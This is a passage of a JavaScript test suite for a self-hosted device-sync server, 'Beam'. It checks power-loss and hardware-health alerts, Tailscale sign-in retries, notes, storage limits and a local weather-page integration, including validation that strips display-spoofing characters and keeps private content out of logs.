    // 2. another power loss minutes later, and HW Blackbox's report of it doesn't come in time: the alert goes without
    // it (the report of the first one isn't taken for it)
    const lost2 = Date.now() - 60e3;
    r = await post(s, '/api/devices/me/history', { events: [started(lost2), unclean(lost2 + 3000), signedIn(lost2 + 20e3)] }, pc);
    assert.equal(r.status, 200, r.body);
    await waitFor(() => (s.out.match(/Shop Desktop is back from a power-off: its alert waits/g) || []).length === 2);
    pa = await waitFor(async () => { const a = await powerAlerts(); return a.length === 2 && a; }, 6000);
    assert.equal(pa[0].device, 'hwbpl001351');
    assert.doesNotMatch(pa[0].text, /HW Blackbox/);
    ev.close();
    // 3. nobody signed in yet (its app isn't running): the alert at once; HW Blackbox's report, when it comes, follows
    const lost3 = Date.now() - 30 * 60e3;
    r = await post(s, '/api/devices/me/history', { events: [started(lost3), unclean(lost3 + 3000)] }, office);
    assert.equal(r.status, 200, r.body);
    pa = await waitFor(async () => { const a = await powerAlerts(); return a.length === 3 && a; });
    assert.equal(pa[0].device, 'office01351');
    assert.match(pa[0].text, /^Office Desktop went down without warning .*Nobody has signed in on it since/);
    assert.equal((await put(office, { hwBlackbox: { version: '1.1.3', powerOff: { up: lost3 + 15e3, down: lost3 - 5000, rails: { v12: 12.2 } } } })).status, 204);
    pa = await waitFor(async () => { const a = await powerAlerts(); return a.length === 4 && a; });
    assert.equal(pa[0].level, 'info');
    assert.ok(pa[0].text.startsWith('Office Desktop, back since '), pa[0].text);
    assert.ok(pa[0].text.endsWith(`: HW Blackbox's last reading before it went down was at ${clock(lost3 - 5000)}; the power supply then: 12 V rail 12.20 V.`), pa[0].text);
    assert.equal((await put(office, { hwBlackbox: { version: '1.1.3', counts: { ok: 18 }, powerOff: { up: lost3 + 15e3, down: lost3 - 5000 } } })).status, 204);
    await sleep(300);
    assert.equal((await powerAlerts()).length, 4, 'followed once');
    // 4. a PC without HW Blackbox: as before, at once
    const lost4 = Date.now() - 2 * H;
    const ev2 = await openEvents(s.port, plain);
    await ev2.wait('hello');
    r = await post(s, '/api/devices/me/history', { events: [started(lost4), unclean(lost4 + 3000), signedIn(lost4 + 60e3)] }, plain);
    assert.equal(r.status, 200, r.body);
    pa = await waitFor(async () => { const a = await powerAlerts(); return a.length === 5 && a; }, 1000);
    assert.equal(pa[0].device, 'plainpc1351');
    ev2.close();
  } finally { await s.stop(); }
});

test('1.35.1 tailscale whois: no answer once is asked again (automatic sign-in goes on); none twice is no sign-in, as before', async () => {
  const ts = await fakeTailscale({ whois: { '100.64.37.1': { login: 'alice@example.com', node: 'alice-laptop' }, '100.64.37.2': { login: 'alice@example.com', node: 'alice-phone' } } });
  const s = await startServer('whois1351', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket } });
  try {
    ts.failWhois['100.64.37.1'] = 1;
    let r = await post(s, '/api/autopair', { client: 'app', platform: 'web', name: 'Alice browser' }, viaServe('100.64.37.1', 'alice@example.com'));
    assert.equal(r.status, 200, r.body);
    assert.ok(ts.whoisCalls.filter(ip => ip === '100.64.37.1').length >= 2, 'asked again');
    assert.doesNotMatch(s.out, /couldn't confirm who 100\.64\.37\.1/);
    ts.failWhois['100.64.37.2'] = 2;
    r = await post(s, '/api/autopair', { client: 'app', platform: 'web', name: 'Alice phone' }, viaServe('100.64.37.2', 'alice@example.com'));
    assert.deepEqual([r.status, r.json.reason], [403, 'whois-unavailable'], r.body);
    assert.match(s.out, /couldn't confirm who 100\.64\.37\.2/);
    // a miss isn't kept for a minute: a few seconds later it's asked again, and answered
    await sleep(5200);
    r = await post(s, '/api/autopair', { client: 'app', platform: 'web', name: 'Alice phone' }, viaServe('100.64.37.2', 'alice@example.com'));
    assert.equal(r.status, 200, r.body);
  } finally { await s.stop(); await ts.close(); }
});

test('1.35.1 `server.js stop` waits for a Beam that takes longer than 2 s to answer (it used to say "not running" and do nothing)', async () => {
  const dir = path.join(TMP, 'stop1351');
  fs.rmSync(dir, { recursive: true, force: true });
  fs.mkdirSync(path.join(dir, 'data'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'data', 'server-id'), 'slowbeam1351');
  fs.writeFileSync(path.join(dir, 'data', 'key'), 'k'.repeat(64));
  const asked = [];
  const slow = http.createServer((req, res) => {
    asked.push(req.url);
    const answer = (code, body) => { res.writeHead(code, { 'Content-Type': 'application/json' }); res.end(JSON.stringify(body)); };
    if (req.url === '/api/admin/shutdown') { answer(200, { ok: true }); setImmediate(() => { slow.close(); slow.closeAllConnections(); }); return; }
    if (req.url === '/api/hello') return setTimeout(() => answer(200, { beam: true, serverId: 'slowbeam1351' }), asked.length === 1 ? 3500 : 0);
    answer(404, {});
  });
  await new Promise(r => slow.listen(8797, '127.0.0.1', r));
  try {
    const r = await runNode(['stop'], serverEnv(8797, dir), { timeout: 60000 });
    assert.equal(r.code, 0, r.out);
    assert.match(r.out, /Beam stopped\./);
    assert.ok(asked.includes('/api/admin/shutdown'), JSON.stringify(asked));
  } finally { try { slow.close(); slow.closeAllConnections(); } catch {} }
});

// ---------------------------------------------------------------- 1.35 HW Blackbox, apps found

test('1.35 HW Blackbox in a PC’s status (its findings, the last power-off; checked; the log gets counts only); an app a PC has already (found, where): not Beam’s to uninstall or update; Beam’s copy installed twice (also)', async () => {
  const s = await startServer('hwb135', 8796);
  try {
    const K = s.key;
    const pc = app(K, 'hwbpc000135', 'Shop Desktop', 'windows', { 'X-Beam-App-Version': '1.27.0', ...from('100.64.35.2') });
    const phone = app(K, 'phone000135', 'Robin Phone', 'android', { 'X-Beam-App-Version': '1.20.1', ...from('100.64.35.4') });
    for (const h of [pc, phone]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    const features = (await s.req('GET', '/api/info', { headers: pc })).json.features;
    assert.ok(features.includes('hw-blackbox') && features.includes('apps-found'), 'the features');
    const logged = re => waitFor(() => re.test(s.out), 5000).then(() => true, () => false);

    // HW Blackbox's findings in the PC's status: what other devices see; direction marks and unknown keys gone
    const put = body => s.req('PUT', '/api/devices/me/status', { headers: json(pc), body: JSON.stringify(body) });
    const up = Date.now() - 3 * 86400e3;
    const hwb = {
      version: '1.1.3', counts: { bad: 1, warn: 1, info: 0, ok: 15 }, port: 9070, at: Date.now() - 60e3, extra: 'left out',
      checks: [{ id: 'problems', level: 'bad', title: 'Problems right now', summary: 'Port 25565 is held by 2 programs' }, { id: 'power', level: 'warn', title: 'Power-offs', summary: '1 in the last 30 days\u202e' }],
      powerOff: { up, down: up - 9200, why: 'It lost power, or froze', rails: { v12: 12.168, v5: 5.07, v33: 3.346 } },
    };
    let r = await put({ hwBlackbox: hwb });
    assert.equal(r.status, 204, r.body);
    const statusOf = async () => (await s.req('GET', '/api/devices', { headers: phone })).json.devices.find(d => d.id === 'hwbpc000135').status;
    assert.deepEqual((await statusOf()).hwBlackbox, {
      version: '1.1.3', counts: { bad: 1, warn: 1, info: 0, ok: 15 }, port: 9070, at: hwb.at,
      checks: [{ id: 'problems', level: 'bad', title: 'Problems right now', summary: 'Port 25565 is held by 2 programs' }, { id: 'power', level: 'warn', title: 'Power-offs', summary: '1 in the last 30 days' }],
      powerOff: { up, down: up - 9200, why: 'It lost power, or froze', rails: { v12: 12.168, v5: 5.07, v33: 3.346 } },
    });
    assert.ok(await logged(/Shop Desktop reports its status: .*HW Blackbox 1\.1\.3 \(1 problem, 1 warning\)/), 'the log: its version and counts');
    assert.doesNotMatch(s.out, /Port 25565|Problems right now/, 'never its findings’ words');
    // gone (uninstalled): null takes it back
    assert.equal((await put({ hwBlackbox: null })).status, 204);
    assert.equal((await statusOf()).hwBlackbox, undefined);
    const check = (o = {}) => ({ level: 'warn', title: 'A check', ...o });
    for (const bad of [
      'yes', { counts: {} }, { version: 'soon' }, { version: '1.1', checks: 'none' }, { version: '1.1', checks: [check({ level: 'ok' })] },
      { version: '1.1', checks: Array(13).fill(check()) }, { version: '1.1', checks: [check({ title: '' })] }, { version: '1.1', checks: [check({ title: 't'.repeat(81) })] },
      { version: '1.1', checks: [check({ summary: 's'.repeat(301) })] }, { version: '1.1', counts: { bad: -1 } }, { version: '1.1', powerOff: { down: up } },
      { version: '1.1', powerOff: { up, down: up + 1 } }, { version: '1.1', powerOff: { up, rails: { v12: 40 } } }, { version: '1.1', powerOff: { up: Date.now() + 5 * 86400e3 } },
      { version: '1.1', port: 0 }, { version: '1.1', at: 'now' },
    ]) {
      assert.equal((await put({ hwBlackbox: bad })).status, 400, JSON.stringify(bad).slice(0, 120));
    }

    // An app the PC has already, not from Beam: "found" (where), never uninstalled or updated by Beam
    const file = async (q, body) => (await s.req('PUT', `/api/apps/file?${new URLSearchParams(q)}`, { headers: { ...phone, 'Content-Type': 'application/octet-stream' }, body: Buffer.from(body) })).json.app;
    const tool = await file({ name: 'Tool.exe', label: 'Tool', version: '2.0' }, 'MZ tool');
    const kit = await file({ name: 'Kit.exe', label: 'Kit', version: '1.0' }, 'MZ kit');
    assert.ok(tool?.id && kit?.id, 'two apps');
    r = await post(s, `/api/apps/${tool.id}/install`, { devices: ['hwbpc000135'] }, phone);
    assert.equal(r.status, 200, r.body);
    const report = (id, body) => post(s, '/api/devices/me/apps', { id, ...body }, pc);
    assert.equal((await report(tool.id, { state: 'found', version: '2.0.1', where: 'C:\\Program Files\\Tool\u202e' })).status, 204);
    const list = async () => (await s.req('GET', '/api/apps', { headers: phone })).json.apps;
    const onPc = async id => (await list()).find(a => a.id === id).on.hwbpc000135;
    assert.deepEqual(pick(await onPc(tool.id), ['state', 'version', 'where']), { state: 'found', version: '2.0.1', where: 'C:\\Program Files\\Tool' });
    assert.ok(await logged(/Shop Desktop has Tool 2\.0\.1 already, not from Beam: not installed again/), 'logged');
    r = await post(s, `/api/apps/${tool.id}/uninstall`, { devices: ['hwbpc000135'] }, phone);
    assert.equal(r.status, 409, 'not Beam’s to uninstall');
    const ev = await openEvents(s.port, pc);
    await ev.wait('hello');
    await sleep(300);
    assert.equal((await file({ name: 'Tool.exe', app: tool.id, version: '2.1' }, 'MZ tool 2.1'))?.version, '2.1');
    await sleep(500);
    assert.ok(!ev.events.some(e => e.event === 'app-install' && e.data.id === tool.id), 'a new version isn’t offered to it');
    assert.equal((await onPc(tool.id)).state, 'found');
    ev.close();
    // At its start: still there (found, where); Beam's own Kit with another install of it elsewhere (also)
    assert.equal((await report(kit.id, { state: 'installed', version: '1.0' })).status, 204);
    const putApps = items => s.req('PUT', '/api/devices/me/apps', { headers: json(pc), body: JSON.stringify({ apps: items }) });
    assert.equal((await putApps([{ id: tool.id, version: '2.0.2', found: true, where: 'C:\\Program Files\\Tool' }, { id: kit.id, version: '1.0', also: 'C:\\Users\\robin\\AppData\\Local\\Programs\\Kit' }])).status, 204);
    assert.deepEqual(pick(await onPc(tool.id), ['state', 'version', 'where', 'also']), { state: 'found', version: '2.0.2', where: 'C:\\Program Files\\Tool' });
    assert.deepEqual(pick(await onPc(kit.id), ['state', 'version', 'where', 'also']), { state: 'installed', version: '1.0', also: 'C:\\Users\\robin\\AppData\\Local\\Programs\\Kit' });
    assert.equal((await putApps([{ id: kit.id, version: '1.0' }])).status, 204);
    assert.equal(await onPc(tool.id), undefined, 'not there any more');
    assert.equal((await onPc(kit.id)).also, undefined, 'the other install gone');
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- 1.34 Notes

test('1.34 Notes: a message to the device you’re on is a note (also with the name "notes", a forward, a file); never pushed; done; the others see it as before', async () => {
  const pushed = [];
  const ntfy = http.createServer((req, res) => {
    let body = '';
    req.on('data', d => { body += d; });
    req.on('end', () => { pushed.push(JSON.parse(body)); res.end('{}'); });
  });
  await new Promise(r => ntfy.listen(8797, '127.0.0.1', r));
  const s = await startServer('notes', 8791, { env: { BEAM_NTFY: 'http://127.0.0.1:8797/beam-test-topic' } });
  try {
    const K = s.key;
    const desk = app(K, 'notesdesk01', 'Desktop', 'windows', from('100.64.91.1'));
    const phone = app(K, 'notesphone1', 'Phone', 'android', from('100.64.91.2'));
    await s.req('GET', '/api/me', { headers: phone });
    assert.ok((await s.req('GET', '/api/info', { headers: desk })).json.features.includes('notes'));
    const ev = await openEvents(s.port, phone);
    await ev.wait('hello');

    // to its own id: a note, seen by the other devices too (every item goes to every stream; apps pick)
    const n1 = await sendText(s, desk, 'buy milk', ['notesdesk01']);
    assert.equal(n1.note, true);
    assert.equal(n1.done, false);
    assert.deepEqual(n1.to, ['notesdesk01']);
    const seen = await ev.wait('item', d => d.id === n1.id);
    assert.equal(seen.data.note, true);
    // the name "notes" (any case, in the body, the header, the query), and a forward to it
    const n2 = await sendText(s, desk, 'second', 'Notes');
    assert.deepEqual([n2.note, n2.to], [true, ['notesdesk01']]);
    let r = await s.req('POST', '/api/text', { headers: { ...desk, 'Content-Type': 'text/plain', 'X-Beam-To': 'notes' }, body: 'from curl' });
    assert.equal(r.status, 201, r.body);
    assert.equal(r.json.note, true);
    r = await s.req('POST', '/api/text?to=NOTES', { headers: { ...desk, 'Content-Type': 'text/plain' }, body: 'from a query' });
    assert.equal(r.json.note, true);
    const msg = await sendText(s, desk, 'hello phone', ['notesphone1']);
    assert.equal(msg.note, undefined, 'a message to another device is no note');
    r = await post(s, `/api/items/${msg.id}/forward`, { to: ['notes'] }, phone);
    assert.equal(r.status, 201, r.body);
    assert.deepEqual([r.json.note, r.json.from, r.json.to], [true, 'notesphone1', ['notesphone1']]);
    const file = await upload(s, phone, 'scan.png', crypto.randomBytes(2000), { to: ['notes'] });
    assert.equal(file.note, true);
    // without a device there's no "you" to note to
    r = await s.req('POST', '/api/text', { headers: { Authorization: `Bearer ${K}`, 'Content-Type': 'application/json' }, body: JSON.stringify({ text: 'x', to: ['notes'] }) });
    assert.equal(r.status, 400);
    assert.match(r.json.error, /Notes belong to a device/);
    // several targets, itself among them: a message as before
    const both = await sendText(s, desk, 'to both', ['notesdesk01', 'notesphone1']);
    assert.equal(both.note, undefined);

    // done: notes only, any device, in lists and update events
    r = await s.req('PATCH', `/api/items/${n1.id}`, { headers: json(phone), body: JSON.stringify({ done: true }) });
    assert.equal(r.status, 200, r.body);
    assert.equal(r.json.done, true);
    assert.equal((await ev.wait('update', d => d.id === n1.id && d.done === true)).data.done, true);
    assert.equal((await s.req('PATCH', `/api/items/${msg.id}`, { headers: json(desk), body: JSON.stringify({ done: true }) })).status, 400, 'only a note');
    assert.equal((await s.req('PATCH', `/api/items/${n1.id}`, { headers: json(desk), body: JSON.stringify({ done: 'yes' }) })).status, 400);
    r = await s.req('PATCH', `/api/items/${n1.id}`, { headers: json(desk), body: JSON.stringify({ done: false }) });
    assert.equal(r.json.done, false);
    const listed = (await s.req('GET', '/api/items', { headers: phone })).json.items;
    const noteIds = listed.filter(i => i.note).map(i => i.id);
    assert.equal(noteIds.length, 6, 'the six notes: two texts, curl, the query, the forward, the file');
    for (const id of [n1.id, n2.id, file.id]) assert.ok(noteIds.includes(id));
    assert.equal(listed.find(i => i.id === msg.id).note, undefined);
    assert.equal(listed.find(i => i.id === msg.id).done, undefined, 'a message carries no done');

    // pushed: the message to the phone and the one to both, never a note
    await waitFor(() => pushed.length >= 2);
    await sleep(300);
    assert.equal(pushed.length, 2, JSON.stringify(pushed.map(p => p.title)));

    // the log says a note was made, never its words
    const logText = fs.readFileSync(path.join(s.data, 'logs', 'server.log'), 'utf8');
    assert.match(logText, /Noted text \(8 characters\) on Desktop/);
    assert.doesNotMatch(logText, /buy milk/);

    // a device named "Notes" is a device first
    await s.req('GET', '/api/me', { headers: app(K, 'notesnamed1', 'Notes', 'windows', from('100.64.91.3')) });
    const named = await sendText(s, desk, 'to the device', ['notes']);
    assert.deepEqual([named.to, named.note], [['notesnamed1'], undefined]);
    ev.close();
  } finally { await s.stop(); await new Promise(r => ntfy.close(r)); }
});

test('1.34 Notes: the age clean-up, the item limit and the storage limit keep notes as they keep pinned items', async () => {
  const dir = path.join(TMP, 'notes-keep', 'data');
  fs.rmSync(path.join(TMP, 'notes-keep'), { recursive: true, force: true });
  fs.mkdirSync(dir, { recursive: true });
  const day = 86400e3;
  const mk = (id, ageDays, extra = {}) => ({ id, kind: 'text', text: id, from: 'aaaaaaaa02', device: 'A', to: ['bbbbbbbb02'], delivered: { bbbbbbbb02: 1 }, ts: Date.now() - ageDays * day, ...extra });
  fs.writeFileSync(path.join(dir, 'devices.json'), JSON.stringify({ aaaaaaaa02: { id: 'aaaaaaaa02', name: 'A', platform: 'windows', firstSeen: 1, lastSeen: Date.now() }, bbbbbbbb02: { id: 'bbbbbbbb02', name: 'B', platform: 'android', firstSeen: 1, lastSeen: Date.now() } }));
  fs.writeFileSync(path.join(dir, 'items.json'), JSON.stringify([
    mk('1000000000000001', 400, { to: ['aaaaaaaa02'], delivered: {} }), // a note from before 1.34 (to itself)
    mk('1000000000000002', 400), // an old message: goes
    mk('1000000000000003', 1, { to: ['aaaaaaaa02'], delivered: {} }),
    mk('1000000000000004', 2),
    mk('1000000000000005', 3),
  ]));
  const s = await startServer('notes-keep', 8791, { keep: true, env: { BEAM_MAX_STORAGE_GB: String(2.5 / 1024) } }); // 2.5 MB
  try {
    const h = app(s.key, 'aaaaaaaa02', 'A');
    let items = (await s.req('GET', '/api/items', { headers: h })).json.items;
    assert.deepEqual(items.map(i => i.id).sort(), ['1000000000000001', '1000000000000003', '1000000000000004', '1000000000000005'], 'the old note stayed');
    assert.equal(items.find(i => i.id === '1000000000000001').note, true, 'an old message to itself counts as a note');
    let r = await s.req('PATCH', '/api/settings', { headers: json(h), body: JSON.stringify({ maxItems: 2 }) });
    assert.equal(r.status, 200);
    await sleep(300);
    items = (await s.req('GET', '/api/items', { headers: h })).json.items;
    assert.deepEqual(items.map(i => i.id).sort(), ['1000000000000001', '1000000000000003'], 'over the limit the messages went, the notes stayed');
    r = await s.req('PATCH', '/api/settings', { headers: json(h), body: JSON.stringify({ maxItems: 0 }) });
    // a note's file isn't removed to make room (it counts as delivered at once)
    const big = await upload(s, h, 'note.bin', crypto.randomBytes(1_500_000), { to: ['notes'] });
    assert.equal(big.note, true);
    r = await post(s, '/api/uploads', { name: 'two.bin', size: 1_500_000, to: ['bbbbbbbb02'] }, h);
    assert.equal(r.status, 507, 'nothing it may remove');
    assert.equal((await s.req('GET', `/api/items/${big.id}`, { headers: h })).status, 200);
  } finally { await s.stop(); }
});

test('1.36 Weather: LocalCast’s page found among the Sites (titled LocalCast), its summary for the Weather row (read once a minute at most, the last one kept while it’s down), set by hand, off, from BEAM_WEATHER_URL; trusted sign-ins only', async () => {
  // A made-up LocalCast: its page (titled LocalCast) and its page data, as LocalCast 0.27 gives them.
  let reads = 0;
  let down = false;
  const dash = {
    meta: { site: 'Clifford St', locale: 'Biddeford, Maine', units: 'imperial', version: '0.27.0' }, site: { id: 'home', name: 'Biddeford' },
    now: { ts: 1, age_s: 11, temp: 6.07, feels: 5.48, text: 'Partly cloudy', kind: 'partly', day: false, hi: 16, lo: 2.2 },
    days: [{ date: '2026-11-21', hi: 16.04, lo: 2.2, pop: 13, kind: 'partly', text: 'Partly cloudy' }],
    hazards: [{ kind: 'freeze', title: 'Freeze risk', value_c: -1 }, { kind: 'nws', title: 'Winter Storm Watch\u202e', severity: 'Moderate' }, { kind: 'x', title: '' }],
  };
  const lc = http.createServer((req, res) => {
    if (down) { res.writeHead(503); return res.end(); }
    if (req.url === '/api/dashboard') { reads++; res.writeHead(200, { 'Content-Type': 'application/json' }); return res.end(JSON.stringify(dash)); }
    if (req.url === '/other/api/dashboard') { res.writeHead(200, { 'Content-Type': 'application/json' }); return res.end('{"hello": "not LocalCast"}'); }
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end('<!doctype html><html><head><title>LocalCast</title></head><body></body></html>');
  });
  await new Promise(r => lc.listen(8796, '127.0.0.1', r));
  const ts = await fakeTailscale({ whois: { '100.64.36.1': { login: 'robin@example.com', node: 'robin-laptop' }, '100.64.36.2': { login: 'robin@example.com', node: 'robin-tablet' } } });
  const s = await startServer('weather136', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket, BEAM_TAILSCALE_OWNERS: 'robin@example.com' } });
  try {
    const K = s.key;
    const phone = app(K, 'phone00w136', 'Phone', 'android');
    assert.ok((await s.req('GET', '/api/info', { headers: phone })).json.features.includes('weather'));
    const get = (h = phone) => s.req('GET', '/api/weather', { headers: h });
    let r = await get();
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(r.json, { url: null, off: false }, 'none yet');

    // Added as a Site: its title says LocalCast, so it's the weather's page
    r = await post(s, '/api/sites', { url: 'http://127.0.0.1:8796' }, phone);
    assert.equal(r.status, 201, r.body);
    assert.equal(r.json.site.name, 'LocalCast');
    r = await get();
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(pick(r.json, ['url', 'how', 'name', 'locale', 'units', 'now', 'today']), {
      url: 'http://127.0.0.1:8796/', how: 'found', name: 'Biddeford', locale: 'Biddeford, Maine', units: 'imperial',
      now: { temp: 6.1, feels: 5.5, text: 'Partly cloudy', kind: 'partly', day: false, age: 11 },
      today: { hi: 16, lo: 2.2, pop: 13 },
    });
    assert.deepEqual(r.json.hazards, [{ title: 'Freeze risk', kind: 'freeze' }, { title: 'Winter Storm Watch', kind: 'nws', official: true }], 'its hazards, as text (an empty one left out)');
    assert.equal(r.json.error, undefined);
    assert.equal((await s.req('GET', '/api/settings', { headers: phone })).json.weather.how, 'found', 'Settings says where it is from');

    // Read once a minute at most (here 400 ms), one read for several asks at once
    const before = reads;
    await Promise.all([get(), get(), get()]);
    assert.equal(reads, before, 'from the last read');
    await sleep(500);
    await Promise.all([get(), get()]);
    assert.equal(reads, before + 1, 'read again once, for both');

    // Down: the last summary stays, with why
    down = true;
    await sleep(500);
    r = await get();
    assert.equal(r.json.now?.temp, 6.1, 'the last summary');
    assert.match(r.json.error, /answered with 503/);
    assert.ok(r.json.summaryAt < r.json.at, 'when that summary was read');
    down = false;

    // Set by hand: another address (a page that isn't LocalCast's says so); bad ones refused; off; back to found
    const patch = body => s.req('PATCH', '/api/settings', { headers: json(phone), body: JSON.stringify(body) });
    for (const bad of [{ weather: 'http://x/' }, { weather: { url: 'ftp://x/' } }, { weather: { url: 'http://me:pw@x/' } }, { weather: true }]) {
      assert.equal((await patch(bad)).status, 400, JSON.stringify(bad));
    }
    assert.equal((await patch({ weather: { url: 'http://127.0.0.1:8796/other/' } })).status, 200);
    await sleep(500);
    r = await get();
    assert.deepEqual(pick(r.json, ['url', 'how', 'error']), { url: 'http://127.0.0.1:8796/other/', how: 'set', error: 'that isn’t LocalCast’s page' });
    assert.equal(r.json.now, undefined, 'nothing kept from another page');
    assert.equal((await patch({ weather: false })).status, 200);
    assert.deepEqual((await get()).json, { url: null, off: true });
    assert.deepEqual(pick((await s.req('GET', '/api/settings', { headers: phone })).json.weather, ['url', 'off']), { url: null, off: true });
    assert.equal((await patch({ weather: null })).status, 200);
    assert.equal((await get()).json.how, 'found', 'null: found among the Sites again');

    // Not for a sign-in that isn't approved (it names a page on the tailnet), nor changed by one: Robin's laptop
    // (Tailscale's first: approved), then a tablet Tailscale signs in (not approved yet)
    r = await post(s, '/api/autopair', { client: 'app', name: 'Robin laptop', platform: 'windows' }, viaServe('100.64.36.1', 'robin@example.com'));
    assert.equal(r.status, 200, r.body);
    r = await post(s, '/api/autopair', { client: 'app', name: 'Robin tablet', platform: 'android' }, viaServe('100.64.36.2', 'robin@example.com'));
    assert.equal(r.status, 200, r.body);
    const tablet = app(r.json.key, r.json.you, 'Robin tablet', 'android');
    r = await get(tablet);
    assert.equal(r.status, 403, r.body);
    assert.equal(r.json.reason, 'trusted');
    assert.equal((await s.req('PATCH', '/api/settings', { headers: json(tablet), body: JSON.stringify({ weather: false }) })).status, 403);
  } finally {
    await s.stop();
    lc.close();
    await ts.close();
  }

  // BEAM_WEATHER_URL wins and locks it; "off" turns it off
  const e = await startServer('weather136e', 8792, { env: { BEAM_WEATHER_URL: 'http://127.0.0.1:8799/' } });
  try {
    const phone = app(e.key, 'phone01w136', 'Phone', 'android');
    let r = await e.req('GET', '/api/weather', { headers: phone });
    assert.deepEqual(pick(r.json, ['url', 'how']), { url: 'http://127.0.0.1:8799/', how: 'env' });
    assert.equal(r.json.error, 'nothing answers on that port');
    r = await e.req('PATCH', '/api/settings', { headers: json(phone), body: JSON.stringify({ weather: false }) });
    assert.equal(r.status, 409, r.body);
    assert.equal((await e.req('GET', '/api/settings', { headers: phone })).json.weather.fixed, true);
  } finally {
    await e.stop();
  }
});

// ---------------------------------------------------------------- 1.39

test('1.39 health alerts (the 2026-11-21 audit’s F9): a new “Problem” among HW Blackbox’s findings alerts once with its words (the log says only how many); again only after it was gone a while; what a PC showed before 1.39 is taken as known; the switch', async () => {
  let s = await startServer('hwb139', 8796);
  try {
    const K = s.key;
    const pc = app(K, 'hwbpc000139', 'Shop Desktop', 'windows', { 'X-Beam-App-Version': '1.27.0', ...from('100.64.39.2') });
    const phone = app(K, 'phone000139', 'Robin Phone', 'android', { 'X-Beam-App-Version': '1.20.1', ...from('100.64.39.4') });
    for (const h of [pc, phone]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    const put = (...checks) => s.req('PUT', '/api/devices/me/status', { headers: json(pc), body: JSON.stringify({ hwBlackbox: { version: '1.2.0', counts: { bad: checks.filter(c => c.level === 'bad').length, ok: 15 }, checks } }) }).then(r => r.status);
    const health = async () => (await s.req('GET', '/api/alerts', { headers: phone })).json.alerts.filter(a => a.kind === 'health');
    const logged = re => waitFor(() => re.test(s.out), 5000).then(() => true, () => false);
    const count = re => (s.out.match(re) || []).length;
    const ram = { id: 'ram', level: 'bad', title: 'Memory (RAM)', summary: 'A memory error was corrected 3 times' };
    const temp = { id: 'cpu_temp_c', level: 'bad', title: 'CPU temperature', summary: '96 °C at its hottest' };
    const power = { id: 'power', level: 'warn', title: 'Power-offs', summary: '1 in the last 30 days' };
    const one = /HW Blackbox on Shop Desktop found a problem \(its Device info says which\)/g;

    // 1. A problem in its first report: one alert with its words; in the inbox as Beam's, titled HW Blackbox
    assert.equal(await put(ram, power), 204);
    let list = await health();
    assert.equal(list.length, 1, 'one alert');
    assert.deepEqual([list[0].text, list[0].level, list[0].device], ['HW Blackbox on Shop Desktop found a problem: Memory (RAM) (A memory error was corrected 3 times)', 'warn', 'hwbpc000139']);
    const inbox = (await s.req('GET', '/api/inbox', { headers: phone })).json.alerts[0];
    assert.deepEqual([inbox.sender, inbox.title], ['beam', 'HW Blackbox']);
    assert.ok(await logged(/Alert: HW Blackbox on Shop Desktop found a problem \(its Device info says which\)/), 'the log: how many');
    // 2. The same again (a warning's words changed): nothing new. A second problem: an alert for it alone
    assert.equal(await put(ram, { ...power, summary: '2 in the last 30 days' }), 204);
    assert.equal((await health()).length, 1, 'still one');
    assert.equal(await put(ram, temp, power), 204);
    list = await health();
    assert.equal(list.length, 2);
    assert.equal(list[0].text, 'HW Blackbox on Shop Desktop found a problem: CPU temperature (96 °C at its hottest)');
    // 3. Gone and back at once: no alert; gone a while (600 ms in tests, 6 hours for real): both at once, one alert
    assert.equal(await put(power), 204);
    assert.equal(await put(ram, temp, power), 204);
    assert.equal((await health()).length, 2, 'back at once: no alert');
    assert.equal(await put(power), 204);
    await sleep(800);
    assert.equal(await put(ram, temp, power), 204);
    list = await health();
    assert.equal(list.length, 3);
    assert.equal(list[0].text, 'HW Blackbox on Shop Desktop found 2 problems: Memory (RAM) (A memory error was corrected 3 times); CPU temperature (96 °C at its hottest)');
    assert.doesNotMatch(s.out, /Memory \(RAM\)|memory error|CPU temperature|96 °C/, 'never its words in the log');
    // 4. The switch: off, only the log (how many); a bad value refused; on again
    let r = await s.req('PATCH', '/api/settings', { headers: json(phone), body: JSON.stringify({ alerts: { health: false } }) });
    assert.deepEqual([r.status, r.json.alerts.health], [200, false]);
    assert.equal((await s.req('PATCH', '/api/settings', { headers: json(phone), body: JSON.stringify({ alerts: { health: 'no' } }) })).status, 400);
    assert.equal(await put(power), 204);
    await sleep(800);
    const before = count(one);
    assert.equal(await put(ram, power), 204);
    assert.equal((await health()).length, 3, 'switched off: no alert');
    assert.ok(await waitFor(() => count(one) === before + 1, 5000).then(() => true, () => false), 'logged (how many)');
    r = await s.req('PATCH', '/api/settings', { headers: json(phone), body: JSON.stringify({ alerts: { health: true } }) });
    assert.equal(r.status, 200);
    // 5. A PC whose findings were on its page before 1.39 (no record of them): known, no alert; a new one alerts
    await sleep(2500); // (devices.json and alerts.json written)
    await s.stop();
    const file = path.join(s.data, 'devices.json');
    const saved = JSON.parse(fs.readFileSync(file, 'utf8'));
    assert.ok(saved.hwbpc000139.alerted.hwb.ram, 'kept in devices.json');
    delete saved.hwbpc000139.alerted.hwb;
    fs.writeFileSync(file, JSON.stringify(saved));
    s = await startServer('hwb139', 8796, { keep: true });
    assert.equal(await put(ram, power), 204);
    assert.ok(await logged(/Shop Desktop: HW Blackbox's 1 problem on its page already is taken as known/), 'known');
    assert.equal((await health()).length, 3, 'no alert for what it showed already');
    assert.equal(await put(ram, temp, power), 204);
    list = await health();
    assert.equal(list.length, 4);
    assert.equal(list[0].text, 'HW Blackbox on Shop Desktop found a problem: CPU temperature (96 °C at its hottest)');
  } finally { await s.stop(); }
});

test('1.45 a phone’s health (Android 1.24): status `phone` checked field by field (newer keys left out), seen by the other devices; a sample a report (GET /api/devices/{id}/phone, 48 hours); findings (hot, a charger that doesn’t charge, the battery going down with the screen off, weak Wi-Fi, an old patch); a new problem alerts once as “Phone” under the health switch; app names never in the log', async () => {
  const s = await startServer('phone145', 8796);
  try {
    const K = s.key;
    const phone = app(K, 'phone000145', 'Robin Phone', 'android', { 'X-Beam-App-Version': '1.24.0', ...from('100.64.45.4') });
